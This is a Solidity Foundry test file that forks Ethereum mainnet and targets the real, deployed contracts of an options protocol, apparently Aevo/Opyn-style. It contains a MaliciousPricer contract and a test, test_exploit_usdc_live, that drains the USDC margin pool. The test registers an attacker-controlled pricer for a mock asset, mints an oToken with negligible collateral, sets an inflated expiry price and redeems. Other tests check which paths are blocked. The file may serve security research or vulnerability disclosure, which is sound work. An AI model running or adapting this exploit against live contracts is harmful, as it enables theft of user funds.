// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function warp(uint256) external;
    function deal(address, uint256) external;
}
interface IOracle {
    function setAssetPricer(address asset, address pricer) external;
    function getPrice(address asset) external view returns (uint256);
    function getPricer(address asset) external view returns (address);
    function setExpiryPrice(address asset, uint256 expiry, uint256 price) external;
    function isDisputePeriodOver(address asset, uint256 expiry) external view returns (bool);
    function getExpiryPrice(address asset, uint256 expiry) external view returns (uint256, bool);
    function isWhitelistedPricer(address pricer) external view returns (bool);
}
interface IWhitelist {
    function whitelistProduct(address underlying, address strike, address collateral, bool isPut) external;
    function whitelistCollateral(address collateral) external;
    function isWhitelistedCollateral(address collateral) external view returns (bool);
    function isWhitelistedOtoken(address otoken) external view returns (bool);
}
interface IOtokenFactory {
    function createOtoken(address underlying, address strike, address collateral, uint256 strikePrice, uint256 expiry, bool isPut) external returns (address);
}
interface IController {
    struct ActionArgs {
        uint8 actionType;
        address owner;
        address secondAddress;
        address asset;
        uint256 vaultId;
        uint256 amount;
        uint256 index;
        bytes data;
    }
    function operate(ActionArgs[] calldata actions) external;
    function getVault(address owner, uint256 vaultId) external view returns (address[] memory, address[] memory, address[] memory, uint256[] memory, uint256[] memory, uint256[] memory);
    function canSettleAssets(address underlying, address strike, address collateral, uint256 expiry) external view returns (bool);
}
interface IMarginPool { function getStoredBalance(address asset) external view returns (uint256); }
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IPricerGetter { function getPrice(address) external view returns (uint256); }
interface IManualPricer { function setExpiryPriceInOracle(uint256 _expiryTimestamp, uint256 _price) external; function bot() external view returns (address); }
interface IOtoken {
    function underlyingAsset() external view returns (address);
    function strikeAsset() external view returns (address);
    function collateralAsset() external view returns (address);
    function expiryTimestamp() external view returns (uint256);
    function strikePrice() external view returns (uint256);
    function isPut() external view returns (bool);
    function balanceOf(address) external view returns (uint256);
}

contract MaliciousPricer {
    IOracle public immutable oracle;
    address public immutable asset;
    uint256 public price;
    constructor(address _oracle, address _asset, uint256 _price) { oracle = IOracle(_oracle); asset = _asset; price = _price; }
    function getPrice(address) external view returns (uint256) { return price; }
    function setPrice(uint256 p) external { price = p; }
    function setExpiry(uint256 expiry, uint256 p) external { oracle.setExpiryPrice(asset, expiry, p); }
}
contract MockAsset {
    string public name = "Mock Asset"; string public symbol = "MOCK"; uint8 public decimals = 18;
}

contract AevoFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_string(string key, string val);

    address constant ORACLE = 0xb5711dAeC960c9487d95bA327c570a7cCE4982c0;
    address constant WHITELIST = 0x9eb12e23d85760a478Ab7F51AbF1d62A80410b7b;
    address constant OTOKEN_FACTORY = 0x4114b7C04bBbA682130cae2bA26FC5d2473B4Ddc;
    address constant CONTROLLER = 0x4bec71A4Ac41eE9761440F6921DD17bA1C1213B1;
    address constant MARGIN_POOL = 0x3c212A044760DE5a529B3Ba59363ddeCcc2210bE;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant WBTC = 0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599;
    address constant wstETH = 0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0;
    address constant APE = 0x4d224452801ACEd8B2F0aebE155379bb5D594381;
    address constant CL_PRICER = 0x4A355AEcB08A381281cfFb801799faAF025a7EfB;
    address constant UNI_PRICER = 0x3E7DFF38E9d216607e9B5A3c7c35e3E431276e75;
    address constant MP_WBTC = 0xFC988789fC586B8f1d5E03825a9F3614309FB0B7;
    address constant MP_WSTETH = 0x00E81211cE0Fa2A46A2838d6B4861b5Bdb5cc87F;
    address constant COMPETITOR = 0xfa4E1215C3a2D87c7B7A4846917edB724a634E2e;
    address constant COMP_OTOKEN = 0x462C21260a1e68A333fc10164C35c8B6Dd381E4b;
    address constant ATTACKER = address(0xA77AC4E5);

    function setUp() public {
        string memory rpc = vm.envOr("ETH_RPC", string("https://mainnet.gateway.tenderly.co"));
        vm.createSelectFork(rpc, 26740814);
    }

    function test_state_and_gating() public {
        emit log_named_uint("block", block.number);
        emit log_named_uint("ts", block.timestamp);
        emit log_named_uint("storedUSDC", IMarginPool(MARGIN_POOL).getStoredBalance(USDC));
        emit log_named_uint("actualUSDC", IERC20(USDC).balanceOf(MARGIN_POOL));
        emit log_named_uint("storedWBTC", IMarginPool(MARGIN_POOL).getStoredBalance(WBTC));
        emit log_named_uint("storedWSTETH", IMarginPool(MARGIN_POOL).getStoredBalance(wstETH));
        emit log_named_address("pricerWBTC", IOracle(ORACLE).getPricer(WBTC));
        emit log_named_address("pricerWSTETH", IOracle(ORACLE).getPricer(wstETH));
        emit log_named_uint("WBTCprice", IOracle(ORACLE).getPrice(WBTC));
        emit log_named_uint("WSTETHprice", IOracle(ORACLE).getPrice(wstETH));
        emit log_named_uint("competitorOtokenWhitelisted", IWhitelist(WHITELIST).isWhitelistedOtoken(COMP_OTOKEN) ? 1 : 0);
        emit log_named_address("competitorOtokenUnderlying", IOtoken(COMP_OTOKEN).underlyingAsset());
        emit log_named_uint("competitorOtokenExpiry", IOtoken(COMP_OTOKEN).expiryTimestamp());
        emit log_named_uint("competitorOtokenBal", IOtoken(COMP_OTOKEN).balanceOf(COMPETITOR));
        emit log_named_uint("nextExpiryDisputeWBTC", IOracle(ORACLE).isDisputePeriodOver(WBTC, 1798617600) ? 1 : 0);
        (uint256 wprice, bool wfinal) = IOracle(ORACLE).getExpiryPrice(WBTC, 1798617600);
        emit log_named_uint("WBTCexpiryPrice", wprice);
        emit log_named_uint("WBTCexpiryFinal", wfinal ? 1 : 0);

        // 1) cannot replace WBTC pricer with any whitelisted pricer (aggregator/pool zero -> revert)
        (bool okCl,) = ORACLE.call(abi.encodeWithSelector(IOracle.setAssetPricer.selector, WBTC, CL_PRICER));
        emit log_named_uint("setWBTCtoChainlinkOk", okCl ? 1 : 0);
        require(!okCl, "WBTC chainlink replacement unexpectedly ok");
        (bool okUni,) = ORACLE.call(abi.encodeWithSelector(IOracle.setAssetPricer.selector, WBTC, UNI_PRICER));
        emit log_named_uint("setWBTCtoUniswapOk", okUni ? 1 : 0);
        require(!okUni, "WBTC uniswap replacement unexpectedly ok");
        (bool okMp,) = ORACLE.call(abi.encodeWithSelector(IOracle.setAssetPricer.selector, WBTC, MP_WSTETH));
        emit log_named_uint("setWBTCtoOtherManualOk", okMp ? 1 : 0);
        require(!okMp, "WBTC manual replacement unexpectedly ok");
        // 2) ManualPricer bot-only
        (bool okBot,) = MP_WBTC.call(abi.encodeWithSelector(IManualPricer.setExpiryPriceInOracle.selector, 1798617600, 1e12));
        emit log_named_uint("manualSetExpiryAsAttackerOk", okBot ? 1 : 0);
        require(!okBot, "manual pricer unexpectedly callable");
        // 3) whitelisted pricers cannot price WBTC
        (bool okClPrice,) = CL_PRICER.staticcall(abi.encodeWithSelector(IPricerGetter.getPrice.selector, WBTC));
        emit log_named_uint("chainlinkGetPriceWBTCok", okClPrice ? 1 : 0);
        require(!okClPrice, "chainlink prices WBTC unexpectedly");
        (bool okUniPrice,) = UNI_PRICER.staticcall(abi.encodeWithSelector(IPricerGetter.getPrice.selector, WBTC));
        emit log_named_uint("uniswapGetPriceWBTCok", okUniPrice ? 1 : 0);
        require(!okUniPrice, "uniswap prices WBTC unexpectedly");
        // 4) whitelisted pricers cannot price wstETH / other residuals
        (bool okClW,) = CL_PRICER.staticcall(abi.encodeWithSelector(IPricerGetter.getPrice.selector, wstETH));
        require(!okClW, "chainlink prices wstETH unexpectedly");
    }

    function test_exploit_usdc_live() public {
        IController controller = IController(CONTROLLER);
        IMarginPool pool = IMarginPool(MARGIN_POOL);
        IWhitelist whitelist = IWhitelist(WHITELIST);
        IERC20 usdc = IERC20(USDC);
        IOracle oracle = IOracle(ORACLE);
        uint256 poolBefore = pool.getStoredBalance(USDC);
        emit log_named_uint("poolBefore", poolBefore);

        // fund 1 micro-USDC for margin from a USDC holder via storage? Use prank of Uniswap pool as in dossier PoC.
        vm.prank(0x88e6A0c2dDD26FEEb64F039a2c41296FcB3f5640);
        usdc.transfer(ATTACKER, 10);
        uint256 attackerBefore = usdc.balanceOf(ATTACKER);

        MockAsset underlying = new MockAsset();
        MaliciousPricer pricer = new MaliciousPricer(ORACLE, address(underlying), 1);
        uint256 expiry = ((block.timestamp - 28800) / 86400 + 1) * 86400 + 28800;
        emit log_named_uint("expiry", expiry);

        vm.startPrank(ATTACKER);
        oracle.setAssetPricer(address(underlying), address(pricer));
        whitelist.whitelistProduct(address(underlying), USDC, USDC, false);
        address otoken = IOtokenFactory(OTOKEN_FACTORY).createOtoken(address(underlying), USDC, USDC, 1, expiry, false);
        IController.ActionArgs[] memory actions = new IController.ActionArgs[](3);
        actions[0] = IController.ActionArgs({actionType:0,owner:ATTACKER,secondAddress:address(0),asset:address(0),vaultId:1,amount:0,index:0,data:abi.encode(uint256(0))});
        actions[1] = IController.ActionArgs({actionType:5,owner:ATTACKER,secondAddress:ATTACKER,asset:USDC,vaultId:1,amount:1,index:0,data:""});
        actions[2] = IController.ActionArgs({actionType:1,owner:ATTACKER,secondAddress:ATTACKER,asset:otoken,vaultId:1,amount:1e8,index:0,data:""});
        usdc.approve(MARGIN_POOL, type(uint256).max);
        uint256 gasBefore = gasleft();
        controller.operate(actions);
        vm.stopPrank();
        uint256 gasMint = gasBefore - gasleft();

        vm.warp(expiry + 100);
        // Try maximum payout: stored now = poolBefore+1; choose payout = stored+? Max payout <= stored
        uint256 storedAfterDeposit = pool.getStoredBalance(USDC);
        uint256 payoutTarget = storedAfterDeposit; // 847766
        uint256 highPrice = (payoutTarget * 100) + 1;
        vm.prank(ATTACKER);
        pricer.setExpiry(expiry, highPrice);
        vm.warp(expiry + 101);
        require(oracle.isDisputePeriodOver(address(underlying), expiry), "not finalized");
        IController.ActionArgs[] memory redeemActions = new IController.ActionArgs[](1);
        redeemActions[0] = IController.ActionArgs({actionType:8,owner:address(0),secondAddress:ATTACKER,asset:otoken,vaultId:0,amount:1e8,index:0,data:""});
        vm.prank(ATTACKER);
        uint256 g2 = gasleft();
        controller.operate(redeemActions);
        uint256 gasRedeem = g2 - gasleft();
        uint256 attackerAfter = usdc.balanceOf(ATTACKER);
        uint256 poolAfter = pool.getStoredBalance(USDC);
        emit log_named_uint("storedAfterDeposit", storedAfterDeposit);
        emit log_named_uint("poolAfter", poolAfter);
        emit log_named_uint("attackerNetUSDCunits", attackerAfter - attackerBefore);
        emit log_named_uint("gasMint", gasMint);
        emit log_named_uint("gasRedeem", gasRedeem);
        require(attackerAfter > attackerBefore, "not positive");
    }

    function test_wbtc_collateral_blocked() public {
        // attacker creates its own underlying and expiry price, but cannot finalize WBTC collateral price
        MockAsset underlying = new MockAsset();
        MaliciousPricer pricer = new MaliciousPricer(ORACLE, address(underlying), 1);
        uint256 expiry = ((block.timestamp - 28800) / 86400 + 1) * 86400 + 28800;
        vm.startPrank(ATTACKER);
        IOracle(ORACLE).setAssetPricer(address(underlying), address(pricer));
        IWhitelist(WHITELIST).whitelistProduct(address(underlying), USDC, WBTC, false);
        bool canBefore = IController(CONTROLLER).canSettleAssets(address(underlying), USDC, WBTC, expiry);
        emit log_named_uint("canSettleWBTCBefore", canBefore ? 1 : 0);
        vm.stopPrank();
        vm.warp(expiry + 100);
        vm.prank(ATTACKER);
        pricer.setExpiry(expiry, 1e12);
        vm.warp(expiry + 101);
        bool canAfter = IController(CONTROLLER).canSettleAssets(address(underlying), USDC, WBTC, expiry);
        emit log_named_uint("canSettleWBTCAfter", canAfter ? 1 : 0);
        bool canUsdc = IController(CONTROLLER).canSettleAssets(address(underlying), USDC, USDC, expiry);
        emit log_named_uint("canSettleUSDCAfter", canUsdc ? 1 : 0);
        require(!canBefore && !canAfter, "WBTC settlement unexpectedly allowed");
        require(canUsdc, "USDC settlement should be allowed");
    }
}
